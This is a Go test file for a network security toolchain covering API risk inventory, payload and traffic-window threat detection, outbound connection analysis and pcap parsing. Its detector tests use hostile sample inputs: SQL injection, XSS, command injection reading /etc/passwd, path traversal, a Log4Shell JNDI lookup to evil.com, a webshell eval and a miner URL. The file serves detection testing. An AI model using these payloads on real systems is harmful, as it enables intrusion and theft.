package depth

// depth_test.go —— 深度工具链四件套测试（apiinv / threat / outbound / pcap）。

import (
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// ---------------------------------------------------------------------------
// apiinv
// ---------------------------------------------------------------------------

func TestNormalizePath(t *testing.T) {
	cases := map[string]string{
		"/api/user/550e8400-e29b-41d4-a716-446655440000/detail": "/api/user/{id}/detail",
		"/api/order/123456/items":                               "/api/order/{id}/items",
		"/static/abcdef0123456789abcdef0123456789.js":           "/static/abcdef0123456789abcdef0123456789.js", // hex 后跟 .js：Python 前瞻 (?=/|$) 不匹配，原样保留
		"//api//v1///user":                                      "/api/v1/user",
		"/api/user?phone=13800000000":                           "/api/user",
		"":                                                      "/",
	}
	for in, want := range cases {
		if got := NormalizePath(in); got != want {
			t.Errorf("NormalizePath(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestEnrichEndpointsAndLevel(t *testing.T) {
	eps := EnrichEndpoints([]string{
		"DELETE /api/user/{id}?token=abc",
		"POST /api/user",
		"GET /static/logo.png",
		"GET /api/user?id=1", // 与第一条同 (GET, /api/user) 不同于 DELETE
	}, false)
	if len(eps) != 4 {
		t.Fatalf("endpoints = %d, want 4", len(eps))
	}
	del := eps[0]
	if del.Method != "DELETE" || del.NormalizedPath != "/api/user/{id}" {
		t.Errorf("first = %+v", del)
	}
	if del.RiskLevel != "high" {
		t.Errorf("DELETE /user/{id} risk = %q, want high（高危方法+写操作+敏感参数+IDOR）", del.RiskLevel)
	}
	if get := eps[2]; get.RiskLevel != "low" {
		t.Errorf("static risk = %q, want low", get.RiskLevel)
	}
}

func TestBuildInventoryOrder(t *testing.T) {
	inv := BuildInventory("10.0.0.1", []string{
		"GET /health", "POST /api/user", "DELETE /api/file?path=/etc/passwd",
	}, false)
	if inv.Total != 3 || inv.Counts["high"] != 1 || inv.Counts["low"] != 1 {
		t.Errorf("inventory = %+v", inv)
	}
	if len(inv.HighRisk) != 1 || !strings.Contains(inv.HighRisk[0].NormalizedPath, "file") {
		t.Errorf("high risk = %+v", inv.HighRisk)
	}
}

// ---------------------------------------------------------------------------
// threat
// ---------------------------------------------------------------------------

func TestScanPayloadRules(t *testing.T) {
	cases := map[string]string{
		"1' or '1'='1":                     "IDS-SQLI",
		"1 union all select password from users": "IDS-SQLI",
		"<script>alert(document.cookie)</script>": "IDS-XSS",
		"; cat /etc/passwd":                "IDS-CMDI",
		"GET /../../etc/passwd":            "IDS-TRAVERSAL",
		"${jndi:ldap://evil.com/a}":        "IDS-LOG4J",
		"eval($_POST['cmd'])":              "IDS-WEBSHELL",
		"stratum+tcp://pool.example.com":   "IDS-MINER",
	}
	for payload, wantRule := range cases {
		findings := ScanPayload(payload, nil)
		found := false
		for _, f := range findings {
			if f.RuleID == wantRule {
				found = true
				if f.MITRETactic == "" || f.AttackType == "" {
					t.Errorf("%s missing ATT&CK fields: %+v", wantRule, f)
				}
			}
		}
		if !found {
			t.Errorf("payload %q should hit %s, got %+v", payload, wantRule, findings)
		}
	}
	// 正常流量不误报
	if hits := ScanPayload("GET /health HTTP/1.1", nil); len(hits) != 0 {
		t.Errorf("benign payload hit: %+v", hits)
	}
}

func TestScanWindows(t *testing.T) {
	cfg := DefaultWindowConfig()
	// 端口扫描：单源 25 个不同端口
	var events []NormalizedEvent
	for p := 1; p <= 25; p++ {
		events = append(events, NormalizedEvent{Ts: float64(p), SrcIP: "10.0.0.66", DstIP: "10.0.0.1", DstPort: p})
	}
	findings := ScanWindows(events, cfg)
	scanOK := false
	for _, f := range findings {
		if f.RuleID == "IDS-WIN-PORTSCAN" && f.Target == "10.0.0.66" {
			scanOK = true
		}
	}
	if !scanOK {
		t.Errorf("port scan not detected: %+v", findings)
	}

	// DDoS：100 事件、10 源
	events = nil
	for i := 0; i < 100; i++ {
		events = append(events, NormalizedEvent{
			Ts: float64(i), SrcIP: "10.0.1." + string(rune('0'+i%10)), DstIP: "10.0.0.2", DstPort: 80,
		})
	}
	findings = ScanWindows(events, cfg)
	ddosOK := false
	for _, f := range findings {
		if f.RuleID == "IDS-WIN-DDOS" {
			ddosOK = true
		}
	}
	if !ddosOK {
		t.Errorf("ddos not detected: %+v", findings)
	}

	// 暴力破解：认证端口 5 次失败
	events = nil
	for i := 0; i < 5; i++ {
		events = append(events, NormalizedEvent{
			Ts: float64(i), SrcIP: "10.0.0.99", DstIP: "10.0.0.3", DstPort: 22,
			Payload: "Failed password for root",
		})
	}
	findings = ScanWindows(events, cfg)
	bruteOK := false
	for _, f := range findings {
		if f.RuleID == "IDS-WIN-BRUTE" && strings.Contains(f.Target, ":22(SSH)") {
			bruteOK = true
		}
	}
	if !bruteOK {
		t.Errorf("brute force not detected: %+v", findings)
	}

	// 正常访问不误报
	events = nil
	for i := 0; i < 5; i++ {
		events = append(events, NormalizedEvent{Ts: float64(i), SrcIP: "10.0.0.7", DstIP: "10.0.0.2", DstPort: 80, Payload: "GET /health"})
	}
	if hits := ScanWindows(events, cfg); len(hits) != 0 {
		t.Errorf("benign events should not trigger: %+v", hits)
	}
}

func TestNormalizeEventsAliases(t *testing.T) {
	evs := NormalizeEvents([]map[string]any{
		{"time": "2026-12-04T10:00:00Z", "src": "1.2.3.4", "dst": "5.6.7.8", "dport": float64(443), "protocol": "tcp"},
	})
	if len(evs) != 1 || evs[0].SrcIP != "1.2.3.4" || evs[0].DstPort != 443 || evs[0].Proto != "TCP" {
		t.Errorf("normalized = %+v", evs)
	}
}

// ---------------------------------------------------------------------------
// outbound
// ---------------------------------------------------------------------------

func TestClassifyIP(t *testing.T) {
	geo := loadGeoTable("")
	if r := ClassifyIP("10.1.2.3", geo); r.Region != "internal" {
		t.Errorf("private = %+v", r)
	}
	if r := ClassifyIP("8.8.8.8", geo); r.Region != "US" || r.Org != "Google DNS" {
		t.Errorf("google = %+v", r)
	}
	if r := ClassifyIP("1.2.3.4", geo); r.Region != "unknown" {
		t.Errorf("uncatalogued = %+v", r)
	}
	if r := ClassifyIP("not-an-ip", geo); r.Region != "invalid" {
		t.Errorf("invalid = %+v", r)
	}
}

func TestLoadConnectionsAndAnalyze(t *testing.T) {
	dir := t.TempDir()
	csvPath := filepath.Join(dir, "conn.csv")
	content := "源地址,目的地址,端口,协议,应用\n" +
		"10.0.0.1,8.8.8.8,53,udp,dns\n" +
		"10.0.0.1,8.8.8.8,53,udp,dns\n" + // 重复（应去重）
		"10.0.0.2,52.95.255.1,443,tcp,s3\n" +
		"10.0.0.3,10.0.0.9,445,tcp,smb\n" + // 内网
		"10.0.0.4,114.114.114.114,53,udp,dns\n" // 境内（种子表无 CN → unknown 但…114 未收录）
	_ = os.WriteFile(csvPath, []byte(content), 0o600)
	rows, err := LoadConnections(csvPath)
	if err != nil {
		t.Fatal(err)
	}
	if len(rows) != 5 {
		t.Fatalf("rows = %d, want 5", len(rows))
	}
	if rows[0].SrcIP != "10.0.0.1" || rows[0].DstIP != "8.8.8.8" || rows[0].App != "dns" {
		t.Errorf("cn alias not normalized: %+v", rows[0])
	}
	rep := AnalyzeOutbound(rows, "", nil)
	// 8.8.8.8（US）去重后 1 条 + 52.95.255.1（AWS/US）1 条；114.114.114.114 → unknown（计入出境+unknown）
	if len(rep.Outbound) != 3 {
		t.Errorf("outbound = %d (%+v), want 3", len(rep.Outbound), rep.Outbound)
	}
	if rep.Internal != 1 {
		t.Errorf("internal = %d, want 1", rep.Internal)
	}
	if rep.UnknownCount != 1 {
		t.Errorf("unknown = %d, want 1", rep.UnknownCount)
	}
	if !strings.Contains(rep.Summary, "疑似出境 3 条") {
		t.Errorf("summary = %q", rep.Summary)
	}
}

func TestOutboundJSONLAndDomainMap(t *testing.T) {
	dir := t.TempDir()
	p := filepath.Join(dir, "conn.jsonl")
	_ = os.WriteFile(p, []byte(
		`{"src_ip":"10.0.0.1","dst_domain":"s3.amazonaws.com","port":443,"app":"s3"}`+"\n"), 0o600)
	rows, err := LoadConnections(p)
	if err != nil {
		t.Fatal(err)
	}
	rep := AnalyzeOutbound(rows, "", map[string]string{"s3.amazonaws.com": "52.219.0.1"})
	if len(rep.Outbound) != 1 || rep.Outbound[0].DstIP != "52.219.0.1" {
		t.Errorf("domain map resolution failed: %+v", rep.Outbound)
	}
}

// ---------------------------------------------------------------------------
// pcap
// ---------------------------------------------------------------------------

// buildPcapLE 构造小端微秒 pcap 文件。
func buildPcapLE(t *testing.T, linkType int, frames [][]byte) []byte {
	t.Helper()
	out := []byte{}
	var gh [24]byte
	binary.LittleEndian.PutUint32(gh[0:], 0xa1b2c3d4)
	binary.LittleEndian.PutUint16(gh[4:], 2)
	binary.LittleEndian.PutUint16(gh[6:], 4)
	binary.LittleEndian.PutUint32(gh[16:], 262144)
	binary.LittleEndian.PutUint32(gh[20:], uint32(linkType))
	out = append(out, gh[:]...)
	for i, f := range frames {
		var rh [16]byte
		binary.LittleEndian.PutUint32(rh[0:], uint32(1700000000+i))
		binary.LittleEndian.PutUint32(rh[4:], 0)
		binary.LittleEndian.PutUint32(rh[8:], uint32(len(f)))
		binary.LittleEndian.PutUint32(rh[12:], uint32(len(f)))
		out = append(out, rh[:]...)
		out = append(out, f...)
	}
	return out
}

// ethernetIPv4TCP 构造 Ethernet+IPv4+TCP 帧（校验和填 0，不影响解析）。
func ethernetIPv4TCP(t *testing.T, srcIP, dstIP string, sport, dport int, seq uint32, payload string) []byte {
	t.Helper()
	tcp := []byte{}
	appendU16 := func(v uint16) { tcp = append(tcp, byte(v>>8), byte(v)) }
	appendU32 := func(v uint32) { tcp = append(tcp, byte(v>>24), byte(v>>16), byte(v>>8), byte(v)) }
	appendU16(uint16(sport))
	appendU16(uint16(dport))
	appendU32(seq)
	appendU32(1)
	tcp = append(tcp, 0x50, 0x18, 0xff, 0xff, 0, 0, 0, 0)
	tcp = append(tcp, payload...)

	ip := []byte{}
	appendIPU16 := func(v uint16) { ip = append(ip, byte(v>>8), byte(v)) }
	totalLen := 20 + len(tcp)
	ip = append(ip, 0x45, 0x00)
	appendIPU16(uint16(totalLen))
	ip = append(ip, 0, 1, 0, 0, 64, 6, 0, 0)
	src := MustParseIP4(t, srcIP)
	dst := MustParseIP4(t, dstIP)
	ip = append(ip, src...)
	ip = append(ip, dst...)
	ip = append(ip, tcp...)

	frame := []byte{0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 2, 0x08, 0x00}
	return append(frame, ip...)
}

// MustParseIP4 解析点分 IPv4。
func MustParseIP4(t *testing.T, s string) []byte {
	t.Helper()
	ip := strings.Split(s, ".")
	if len(ip) != 4 {
		t.Fatalf("bad ip %q", s)
	}
	out := make([]byte, 4)
	for i, p := range ip {
		v := 0
		for _, ch := range p {
			v = v*10 + int(ch-'0')
		}
		out[i] = byte(v)
	}
	return out
}

func writePcap(t *testing.T, dir string, data []byte) string {
	t.Helper()
	p := filepath.Join(dir, "test.pcap")
	if err := os.WriteFile(p, data, 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestPcapHTTPSQLiDetection(t *testing.T) {
	dir := t.TempDir()
	rulesDir := filepath.Join("..", "..", "..", "rules")
	frames := [][]byte{
		ethernetIPv4TCP(t, "10.0.0.5", "93.184.216.34", 50001, 80, 1000,
			"GET /api/user?id=1'+or+'1'='1 HTTP/1.1\r\nHost: victim.example\r\n\r\n"),
		ethernetIPv4TCP(t, "10.0.0.5", "93.184.216.34", 50001, 80, 1075,
			"GET /health HTTP/1.1\r\nHost: victim.example\r\n\r\n"),
	}
	p := writePcap(t, dir, buildPcapLE(t, linkEthernet, frames))
	rep, err := ParsePcapFile(p, rulesDir)
	if err != nil {
		t.Fatal(err)
	}
	if rep.Packets != 2 || rep.TCPFlows != 1 {
		t.Errorf("packets=%d flows=%d (同四元组两请求=同一流管线化)", rep.Packets, rep.TCPFlows)
	}
	if len(rep.HTTPRequests) != 2 {
		t.Fatalf("http requests = %+v", rep.HTTPRequests)
	}
	if rep.HTTPRequests[0].Host != "victim.example" {
		t.Errorf("host = %q", rep.HTTPRequests[0].Host)
	}
	sqli := false
	for _, f := range rep.Findings {
		if f.RuleID == "IDS-SQLI" {
			sqli = true
		}
	}
	if !sqli {
		t.Errorf("SQLi not detected in pcap payload: %+v", rep.Findings)
	}
	// 外部目标（93.184.216.34 未收录 → unknown 区域，仍记录）
	if len(rep.ExternalTargets) != 1 || rep.ExternalTargets[0].IP != "93.184.216.34" {
		t.Errorf("external targets = %+v", rep.ExternalTargets)
	}
}

func TestPcapTCPReassembly(t *testing.T) {
	dir := t.TempDir()
	// 一次 HTTP 请求跨两个 TCP 段（seq 乱序到达 + 重叠）
	half1 := "GET /api/search?q=<scr"
	half2 := "ipt>alert(1)</script> HTTP/1.1\r\nHost: x\r\n\r\n"
	// seq 衔接（half1 22B: 100-121，half2 43B: 122-164），乱序到达：后段先入文件
	frames := [][]byte{
		ethernetIPv4TCP(t, "10.0.0.9", "10.0.0.2", 6000, 8080, uint32(100+len(half1)), half2),
		ethernetIPv4TCP(t, "10.0.0.9", "10.0.0.2", 6000, 8080, 100, half1),
	}
	p := writePcap(t, dir, buildPcapLE(t, linkEthernet, frames))
	rep, err := ParsePcapFile(p, "")
	if err != nil {
		t.Fatal(err)
	}
	if len(rep.HTTPRequests) != 1 {
		t.Fatalf("http = %+v", rep.HTTPRequests)
	}
	if !strings.Contains(rep.HTTPRequests[0].URL, "<script>alert(1)") {
		t.Errorf("reassembly broken: %q", rep.HTTPRequests[0].URL)
	}
}

func TestPcapngAndTLS(t *testing.T) {
	dir := t.TempDir()
	frame := ethernetIPv4TCP(t, "10.0.0.5", "93.184.216.34", 50002, 443, 2000,
		string([]byte{0x16, 0x03, 0x01, 0x00, 0x05, 0x01, 0x00, 0x00, 0x01, 0x00}))
	// pcapng 容器
	var buf []byte
	appendBlock := func(btype uint32, body []byte) {
		total := 12 + len(body)
		var hdr [8]byte
		binary.LittleEndian.PutUint32(hdr[0:], btype)
		binary.LittleEndian.PutUint32(hdr[4:], uint32(total))
		buf = append(buf, hdr[:]...)
		buf = append(buf, body...)
		buf = append(buf, byte(total), 0, 0, 0)
	}
	shbBody := make([]byte, 16)
	binary.LittleEndian.PutUint32(shbBody[0:4], 0x1A2B3C4D) // byte-order magic（SHB body 起始）
	appendBlock(0x0A0D0D0A, shbBody)
	idbBody := make([]byte, 8)
	binary.LittleEndian.PutUint16(idbBody[0:2], uint16(linkEthernet))
	appendBlock(0x00000001, idbBody)
	epbBody := make([]byte, 20+len(frame))
	binary.LittleEndian.PutUint32(epbBody[16:20], uint32(len(frame)))
	copy(epbBody[20:], frame)
	appendBlock(0x00000006, epbBody)

	p := filepath.Join(dir, "test.pcapng")
	if err := os.WriteFile(p, buf, 0o600); err != nil {
		t.Fatal(err)
	}
	rep, err := ParsePcapFile(p, "")
	if err != nil {
		t.Fatal(err)
	}
	if rep.Packets != 1 || rep.TLSRecords != 1 {
		t.Errorf("packets=%d tls=%d", rep.Packets, rep.TLSRecords)
	}
	if len(rep.HTTPRequests) != 0 {
		t.Errorf("TLS stream misread as HTTP: %+v", rep.HTTPRequests)
	}
}

func TestPcapBadFile(t *testing.T) {
	dir := t.TempDir()
	p := filepath.Join(dir, "bad.pcap")
	_ = os.WriteFile(p, []byte("not a pcap"), 0o600)
	if _, err := ParsePcapFile(p, ""); err == nil {
		t.Error("bad magic should fail")
	}
	// 截断文件不 panic
	_ = os.WriteFile(p, buildPcapLE(t, linkEthernet, [][]byte{
		ethernetIPv4TCP(t, "10.0.0.1", "10.0.0.2", 1, 2, 1, "GET / HTTP/1.1\r\nHost: x\r\n\r\n"),
	})[:30], 0o600)
	if _, err := ParsePcapFile(p, ""); err != nil {
		t.Errorf("truncated tail should not error: %v", err)
	}
}
